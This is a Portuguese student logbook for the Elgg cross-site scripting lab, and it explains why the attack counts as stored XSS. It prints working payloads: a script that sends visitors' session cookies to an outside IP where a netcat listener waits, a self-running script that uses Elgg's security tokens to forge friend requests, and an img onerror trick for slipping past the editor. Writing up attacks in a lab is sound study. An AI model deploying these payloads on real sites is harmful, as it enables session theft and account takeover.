# Trabalho realizado na semana #7

#Cross-Site Scripting (XSS)


## **Questão 1**

### **Task 1-4**

#### **Task 1: Inserção de Mensagem Maliciosa para Exibir uma Janela de Alerta**

**Objetivo**: Incorporar um programa em JavaScript no perfil do utilizador na aplicação Elgg, de modo que, ao ser visualizado por outro utilizador, o código JavaScript seja executado e uma janela de alerta seja exibida.

**Passos realizados**:
1. Acedeu-se ao campo _Brief Description_ no perfil do utilizador, identificado como vulnerável a código malicioso.
2. Inseriu-se o seguinte código no campo mencionado:
`   <script>alert('XSS');</script>`

![1](assets/LOGBOOK_7_images/LOGBOOK7_1.png)

3. Guardaram-se as alterações no perfil e visualizou-se a página para confirmar que o código malicioso era executado ao carregar o perfil.
4. Testou-se a execução do ataque com outro utilizador, verificando que o JavaScript também era executado ao aceder ao perfil.

![2](assets/LOGBOOK_7_images/LOGBOOK7_2.png)

**Conclusão**: Este teste confirmou a vulnerabilidade e demonstrou como a ausência de sanitização na entrada de dados permite a execução de scripts não autorizados.


#### **Task 2: Exibição de Cookies do Utilizador na Janela de Alerta**
**Objetivo**: Modificar o script para que, ao ser executado, a janela de alerta mostre os cookies do utilizador que visita o perfil.

**Passos realizados:**

1. Utilizou-se o mesmo campo Brief Description e alterou-se o script para:
`<script>alert(document.cookie);</script>`

![3](assets/LOGBOOK_7_images/LOGBOOK7_3.png)

2. Testou-se novamente com outro utilizador a visualização do perfil.
3. Verificou-se que a janela de alerta exibia os cookies da sessão do utilizador que visualizava o perfil.

![4](assets/LOGBOOK_7_images/LOGBOOK7_4.png)

**Conclusão**: Este ataque demonstrou a capacidade de expor informações sensíveis do utilizador, como cookies de sessão, que podem ser usados para comprometer a conta.


#### **Task 3: Roubo de Cookies do Utilizador**
**Objetivo**: Desenvolver um ataque mais avançado, enviando os cookies do utilizador para o atacante.

**Passos realizados:**
1. Modificou-se o script para incluir um envio automático dos cookies para um servidor de controlo (atacante).
2. Utilizou-se o seguinte script:
`<script>document.write('<img src="http://35.175.234.53:5555?c=' + escape(document.cookie) + '">');</script>`

![5](assets/LOGBOOK_7_images/LOGBOOK7_5.png)

3. Configurou-se o netcat no servidor atacante para ouvir na porta 5555, com o comando:
`nc -lknv 5555`

![6](assets/LOGBOOK_7_images/LOGBOOK7_6.png)

4. Quando outro utilizador visualizou o perfil, o script enviou automaticamente os cookies da sessão para o servidor atacante.

![7](assets/LOGBOOK_7_images/LOGBOOK7_7.png)

**Conclusão**: Este ataque demonstrou como a execução de JavaScript malicioso pode ser usada para extrair dados críticos de utilizadores sem o seu conhecimento.


#### **Task 4: Tornar-se Amigo da Vítima**

**Objetivo**: Escrever um programa JavaScript malicioso que envie um pedido HTTP do browser da vítima para adicionar Samy como amigo, sem intervenção do atacante.

**Passos realizados**:

1. **Inspeção dos pedidos HTTP ao adicionar um amigo:**
   - Utilizou-se a ferramenta de inspeção HTTP do Firefox para capturar os pedidos enviados ao adicionar um amigo na aplicação Elgg.
   - Foi identificado que o pedido `GET` contém dois parâmetros críticos:
     - `__elgg_ts`: Um timestamp que garante a validade do pedido.
     - `__elgg_token`: Um token de segurança único que autentica o pedido.

2. **Construção do script malicioso:**
   - Com base nos parâmetros necessários, foi modificado o código fornecido para criar o pedido correto.
   - O seguinte código foi inserido no campo **"About Me"** do perfil, com o **modo Text** ativado para evitar alterações no código:
```
   <script type="text/javascript">
   window.onload = function () {
       var Ajax = null;
       var ts = "&__elgg_ts=" + elgg.security.token.__elgg_ts; // Timestamp
       var token = "&__elgg_token=" + elgg.security.token.__elgg_token; // Token de segurança
       // URL para adicionar Samy como amigo
       var sendurl = "http://<elgg_server>/action/friends/add?friend=59" + ts + token;
       // Criar e enviar o pedido AJAX
       Ajax = new XMLHttpRequest();
       Ajax.open("GET", sendurl, true);
       Ajax.send();
   }
   </script>

```

![8](assets/LOGBOOK_7_images/LOGBOOK7_8.png)

3. Execução do ataque:
- Quando um utilizador visualiza o perfil, o código é executado automaticamente no browser da vítima.
- O pedido HTTP é enviado ao servidor Elgg, adicionando-o como amigo da vítima.

![9](assets/LOGBOOK_7_images/LOGBOOK7_9.png)

**Respostas às perguntas**
Questão 1: Qual o propósito das Linhas ➀ e ➁?
**- Linha ➀ (ts):** Este parâmetro fornece o timestamp atual, que é usado para validar o pedido pelo servidor Elgg. Sem ele, o pedido seria rejeitado.
**- Linha ➁ (token)**: Este parâmetro é um token de segurança gerado para o utilizador autenticado. Ele autentica o pedido como legítimo, garantindo que o servidor o aceite. Sem o token, o ataque falharia.


Questão 2: E se apenas o modo Editor estivesse disponível no campo "About Me"?
- Se o modo Editor fosse o único disponível, o ataque poderia falhar devido à inclusão de código HTML adicional ao redor do script.
- Solução alternativa: Ofuscar o código JavaScript dentro de tags `<img>` ou outro elemento que seja processado pelo navegador, contornando a restrição. Por exemplo:
`<img src="x" onerror="window.onload=function(){ /* código malicioso */ }">`



## **Questão 2**

O ataque realizado na **Task 4** enquadra-se na categoria de **Stored XSS**. 

### **Categoria de ataque: Stored XSS**
- **Descrição**: No ataque de **Stored XSS**, o código malicioso é inserido em um campo de entrada e armazenado no servidor, sendo posteriormente executado por outros utilizadores ao interagirem com o conteúdo onde o código foi inserido.
- **Aplicação no ataque**:
  - O código JavaScript malicioso foi inserido no campo **"About Me"** do perfil de Samy e armazenado no servidor Elgg.
  - Cada vez que outro utilizador visualizou o perfil de Samy, o script foi executado automaticamente no browser do utilizador, enviando o pedido para adicionar Samy como amigo.

### **Justificação**
1. **Armazenamento no servidor**:
   - O código malicioso foi guardado no campo de perfil de Samy, tornando-se persistente.
   - Este comportamento é característico de um ataque de **Stored XSS**, onde a execução depende de outros utilizadores acederem ao conteúdo armazenado.

2. **Execução no browser das vítimas**:
   - Quando a página foi carregada no browser de outros utilizadores, o código foi executado no contexto do navegador, confirmando a natureza do ataque como Stored XSS.

### **Por que não é Reflected ou DOM-based?**
- **Reflected XSS**:
  - Reflected XSS ocorre quando o código malicioso é refletido imediatamente na resposta do servidor e não armazenado. Neste caso, o ataque é persistente e depende de conteúdo armazenado no servidor.
- **DOM-based XSS**:
  - DOM-based XSS ocorre exclusivamente no lado cliente, manipulando o DOM sem interação com o servidor. O ataque na Task 4 envolveu interação com o servidor, pois dependia do envio de pedidos HTTP construídos dinamicamente.

---

### **Conclusão**
O ataque realizado enquadra-se exclusivamente como **Stored XSS**, pois o código malicioso foi armazenado no servidor e executado de forma persistente nos browsers das vítimas que acederam ao perfil de Samy.
